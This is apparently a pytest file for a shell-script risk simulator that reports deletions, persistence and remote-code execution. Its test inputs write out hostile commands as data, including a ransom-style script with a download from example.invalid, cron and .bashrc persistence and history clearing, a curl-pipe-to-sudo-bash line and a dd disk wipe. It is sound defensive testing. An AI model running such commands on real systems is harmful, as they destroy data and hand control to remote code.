from firstlight_simulator import LABEL, simulate

HOME = "/home/user"
LISTING = [f"{HOME}/docs/f{i}.docx" for i in range(40)] + [f"{HOME}/.ssh/id_ed25519", "/etc/hosts", f"{HOME}/.bashrc"]


def test_report_is_always_labelled_as_a_simulation_and_touches_nothing_real(tmp_path):
    real = tmp_path / "real.txt"
    real.write_text("keep")
    result = simulate(f"rm -rf {tmp_path}\nrm {real}", listing=[str(real)])
    assert result["label"] == LABEL
    assert real.read_text() == "keep"


def test_ransom_style_script_is_destructive_with_persistence():
    script = """#!/bin/sh
    curl -o /tmp/k https://example.invalid/k
    chmod +x /tmp/k
    rm -rf ~/docs/*
    echo '@reboot /tmp/k' > /etc/cron.d/k
    echo 'nohup /tmp/k &' >> ~/.bashrc
    history -c
    """
    result = simulate(script, listing=LISTING, home=HOME)
    assert result["risk"] == "high"
    assert len(result["affected"]["deleted"]) == 40
    assert "/etc/cron.d/k" in result["persistence"] and f"{HOME}/.bashrc" in result["persistence"]
    assert any("history" in d["command"] for d in result["destructive"])
    assert any(s["line"] == 5 for s in result["needs_admin"])
    assert result["network"]
    assert any("snapshot" in advice for advice in result["containment"])


def test_piping_a_download_into_a_shell_is_flagged_without_guessing_its_effects():
    result = simulate("curl -fsSL https://example.invalid/install.sh | sudo bash", home=HOME)
    assert result["risk"] == "high"
    assert result["steps"][0]["runs_remote_code"]
    assert result["containment"][0].startswith("Do not run it")


def test_harmless_script_is_low_risk_and_unknown_lines_are_listed():
    result = simulate("mkdir -p ~/build\ncd ~/build\nmake -j4\necho done", listing=LISTING, home=HOME)
    assert result["risk"] == "low"
    assert result["affected"]["deleted"] == []
    assert [item["command"] for item in result["not_simulated"]] == ["make -j4"]


def test_system_changes_need_admin_and_disk_wipes_are_destructive():
    result = simulate("systemctl enable evil.service\ndd if=/dev/zero of=/dev/sda bs=1M\nufw disable", home=HOME)
    assert result["persistence"] and len(result["destructive"]) == 2
    assert len(result["needs_admin"]) == 3


def test_paths_cannot_escape_the_sandbox():
    result = simulate("rm -rf ../../../../../../../../../tmp\ntouch ../../../../../../etc/evil", home=HOME)
    assert "/etc/evil" in result["affected"]["created"]


def test_mass_chmod_is_reported():
    result = simulate("chmod 777 ~/docs/*", listing=LISTING, home=HOME)
    assert len(result["affected"]["permissions_changed"]) == 40
    assert result["needs_admin"]


def test_flushing_the_firewall_is_destructive():
    assert simulate("iptables -F", home=HOME)["destructive"]
    assert not simulate("iptables -A INPUT -p tcp --dport 22 -j ACCEPT", home=HOME)["destructive"]
